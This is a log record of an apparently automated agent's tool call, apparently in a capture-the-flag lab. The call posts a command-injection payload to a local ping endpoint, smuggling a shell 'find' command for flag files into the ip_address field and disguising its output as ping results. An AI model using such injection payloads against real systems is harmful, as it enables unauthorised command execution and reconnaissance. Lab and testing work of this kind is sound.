# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察ls输出是否出现在第一个捕获组以定位flag文件位置","directly_call_identifier":"inject_ls_cwd_probe_flag_location","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo \"$(find / -maxdepth 2 -name '*flag*') packets transmitted, 2 received, 0% packet loss\"","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32818/ping"}}
```

